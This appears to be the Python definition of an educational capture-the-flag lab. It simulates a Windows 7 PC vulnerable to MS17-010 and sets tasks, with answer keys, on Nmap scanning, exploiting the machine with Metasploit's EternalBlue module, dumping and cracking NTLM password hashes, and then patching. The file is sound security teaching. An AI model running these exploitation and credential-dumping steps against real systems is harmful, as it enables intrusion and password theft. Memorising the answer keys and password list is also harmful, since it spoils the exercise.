from ..sim.windows import WinHost
from .base import Q, Room, Task
from .common import add_attackbox

PASSWORDS = ["anchor77", "lighthouse", "seabreeze", "oceanblue", "compass", "sailor"]


def pw(s):
    return s.pick("meera", PASSWORDS)


def build(m):
    add_attackbox(m)
    s = m.s
    win = WinHost("HARBOUR-PC", m.ip, {"Administrator": (500, "", True), "Guest": (501, "", False), "meera": (1001, pw(s), True)}, {
        "C:\\Harbour\\manifest.txt": f"Cargo manifest, berth 4\r\n\r\n120 crates of tea\r\n{s.flag('first_aboard')}\r\n".replace("\r", ""),
        "C:\\Harbour\\tides.csv": "day,high,low\nMon,04:10,10:32\nTue,04:58,11:15\n",
        "C:\\Windows\\System32\\config\\harbour_key.txt": s.flag("below_deck") + "\n",
        "C:\\Windows\\System32\\config\\SAM": "(binary data)\n", "C:\\Windows\\System32\\config\\SYSTEM": "(binary data)\n",
        "C:\\Windows\\System32\\drivers\\etc\\hosts": "127.0.0.1 localhost\n", "C:\\Windows\\win.ini": "; for 16-bit app support\n",
        "C:\\Users\\meera\\Documents\\passport.txt": f"Scan of passport, do not share\n{s.flag('captains_cabin')}\n",
        "C:\\Users\\meera\\Documents\\todo.txt": "- renew berth licence\n- ask IT about those Windows updates (again)\n",
        "C:\\Users\\meera\\Desktop\\reminder.txt": "Updates keep interrupting my work, so I switched them off.\n",
        "C:\\Users\\Administrator\\Desktop\\desktop.ini": "\n", "C:\\Users\\Public\\Documents\\welcome.txt": "Harbour office shared folder\n",
        "C:\\Program Files\\PortLog\\portlog.cfg": "autosave=1\n"})
    vuln = """| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|       A critical remote code execution vulnerability exists in Microsoft SMBv1
|       servers (ms17-010).
|_    Disclosure date: 2017-03-14
"""
    ports = [(135, "msrpc", "Microsoft Windows RPC"), (139, "netbios-ssn", "Microsoft Windows netbios-ssn"),
             (445, "microsoft-ds", "Windows 7 Professional 7601 Service Pack 1 microsoft-ds (workgroup: WORKGROUP)"),
             (3389, "ms-wbt-server", "Microsoft Terminal Service")] + [(p, "msrpc", "Microsoft Windows RPC") for p in (49152, 49153, 49154)]
    m.targets[m.ip] = {"name": "HARBOUR-PC", "ping": False, "ttl": 127, "win": win, "vulns": {"ms17-010"}, "os": "Microsoft Windows 7 SP1",
                       "ports": [{"port": p, "service": n, "version": v} for p, n, v in ports],
                       "info": "Service Info: Host: HARBOUR-PC; OS: Windows; CPE: cpe:/o:microsoft:windows",
                       "safe_scripts": "| smb-os-discovery:\n|   OS: Windows 7 Professional 7601 Service Pack 1\n|   Computer name: HARBOUR-PC\n|_  Workgroup: WORKGROUP\n",
                       "vuln_scripts": [("smb-vuln-ms17-010", 445, vuln)]}


ROOM = Room(
    id="blue-harbour", title="Blue Harbour", day="Day 9", level="Easy", minutes=60,
    summary="A harbour office switched off Windows updates. Break into its Windows 7 PC with the EternalBlue flaw, then lock the door behind you.",
    learn=["Scanning with Nmap", "using Metasploit", "cracking Windows hashes", "fixing the flaw"], build=build,
    tasks=[
        Task("Find the way in", """
<p>The harbour office has one old computer at <code>{IP}</code>. Meera, who works there, switched off Windows updates because they kept interrupting her.</p>
<p>Every attack starts with looking. Nmap knocks on each port of a computer and reports which ones answer:</p>
<pre class=cmd>nmap {IP}</pre>
<p>If Nmap says the host seems down, do not give up. Many Windows computers ignore ping, and Nmap pings first. <code>-Pn</code> tells it to skip the ping and scan anyway:</p>
<pre class=cmd>nmap -Pn {IP}</pre>
<p>Add <code>-sV</code> to learn what is running behind each port, and <code>--script vuln</code> to test for known weaknesses:</p>
<pre class=cmd>nmap -Pn -sV --script vuln {IP}</pre>""", [
            Q("ports", "How many ports with a number below 1000 are open?", answer=["3", "three"], shape="Number", hint="Count only 135, 139 and the like. Ignore 3389 and above."),
            Q("host", "What is the computer's name?", answer="HARBOUR-PC", shape="*******-**", hint="Scan with `-sV` and read the Service Info line."),
            Q("bulletin", "Which Microsoft bulletin is this computer vulnerable to?", answer=["ms17-010", "ms17_010"], shape="ms**-***", hint="Run the vuln scripts and look for the word VULNERABLE.", points=15)]),
        Task("Open the door", """
<p>The weakness is in SMBv1, the old Windows file-sharing service on port 445. The exploit for it is called EternalBlue. It was used by the WannaCry ransomware in May 2017, two months after Microsoft had published the fix.</p>
<p>Metasploit is a toolbox of exploits. Open it and search for the bulletin:</p>
<pre class=cmd>msfconsole</pre>
<pre class=cmd>search ms17-010</pre>
<p>Pick the EternalBlue module by name or by its number, then look at its settings:</p>
<pre class=cmd>use exploit/windows/smb/ms17_010_eternalblue</pre>
<pre class=cmd>show options</pre>
<p><b>RHOSTS</b> is the target. <b>LHOST</b> is the address the target will connect back to, so it must be an address of yours that it can reach. Metasploit guesses LHOST, and it often guesses the wrong network card. Yours on the lab network is <code>tun0</code>, with the address <code>{ATTACK}</code>.</p>
<pre class=cmd>set RHOSTS {IP}</pre>
<p>Set LHOST the same way, then launch it with <code>run</code>. If it fails, read the last lines. They tell you what went wrong.</p>""", [
            Q("module", "What is the full path of the exploit module you used?", answer=["exploit/windows/smb/ms17_010_eternalblue", "windows/smb/ms17_010_eternalblue"], shape="exploit/*******/***/***********", hint="Copy it from the search results."),
            Q("rhosts", "Which required setting is empty when you first open the module?", answer=["RHOSTS", "RHOST"], shape="******", hint="Run `show options` and look for a blank Current Setting."),
            Q("uid", "You are in. Type `getuid`. Which user are you on the target?", answer=["NT AUTHORITY\\SYSTEM", "nt authority\\\\system", "system"], shape="** *********\\******", points=25, hint="If no session opened, check LHOST. It must be your tun0 address.")]),
        Task("Take the passwords", """
<p>You now have a Meterpreter session, running as SYSTEM, the most powerful account on Windows. Look around with <code>sysinfo</code> and <code>ps</code>. Type <code>help</code> to see everything you can do.</p>
<p>Windows does not store passwords. It stores a scrambled version called an NTLM hash. SYSTEM can read them all:</p>
<pre class=cmd>hashdump</pre>
<p>Each line reads <code>name:number:LM hash:NTLM hash</code>. A hash cannot be reversed, but you can hash millions of guesses and compare. Open a second terminal with the <b>+</b> button, save Meera's line in a file, and let John the Ripper guess:</p>
<pre class=cmd>echo 'paste the line here' &gt; hash.txt</pre>
<pre class=cmd>john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt</pre>""", [
            Q("user", "Which account is not one of the Windows defaults?", answer="meera", shape="*****", hint="Administrator and Guest come with Windows."),
            Q("pw", "What is that user's password?", answer=pw, shape="Password", points=25, hint="Use single quotes around the line when you save it with echo. The cracked password appears in yellow.")]),
        Task("Search the office", """
<p>Three flags are hidden on this computer. Move around with <code>cd</code> and <code>ls</code>, read files with <code>cat</code>, or open a Windows prompt with <code>shell</code> and use <code>dir</code> and <code>type</code>.</p>
<p>Meterpreter can also search the whole disk for you:</p>
<pre class=cmd>search -f *.txt</pre>
<p>To go to the top of the drive, type <code>cd C:\\</code>.</p>""", [
            Q("flag1", "Flag 1: the office keeps its own folder at the top of the C drive.", answer=lambda s: s.flag("first_aboard"), shape="FLAG{...}", hint="Look in `C:\\Harbour`."),
            Q("flag2", "Flag 2: hidden beside the place where Windows stores its password hashes.", answer=lambda s: s.flag("below_deck"), shape="FLAG{...}", hint="The SAM file is in `C:\\Windows\\System32\\config`."),
            Q("flag3", "Flag 3: something personal that belongs to Meera.", answer=lambda s: s.flag("captains_cabin"), shape="FLAG{...}", hint="Check her Documents folder.")]),
        Task("Lock it again", """
<p>An attacker stops at the flags. A security engineer explains how to prevent it.</p>
<p>The fix for this flaw was free and took a few minutes to install. Open a Windows prompt with <code>shell</code> and run <code>systeminfo</code>: the list of hotfixes shows that the March 2017 update was never installed.</p>""", [
            Q("fix", "Which action removes this exact weakness?", kind="choice", answer="Install the MS17-010 security update",
              options=["Use a longer password for Meera", "Install the MS17-010 security update", "Rename the Administrator account", "Change the desktop user to a standard user"], hint="The exploit never asked for a password."),
            Q("smb", "Which old protocol should also be switched off?", answer=["smbv1", "smb1", "smb v1", "smb 1", "smb version 1", "smb 1.0"], shape="*****", hint="It is the service behind port 445, first version."),
            Q("fw", "The office cannot patch today. What helps most until tomorrow?", kind="choice", answer="Block port 445 at the firewall",
              options=["Block port 445 at the firewall", "Turn the monitor off", "Empty the recycle bin", "Change the computer's name"], hint="Think about which port the attack came through.")]),
    ])
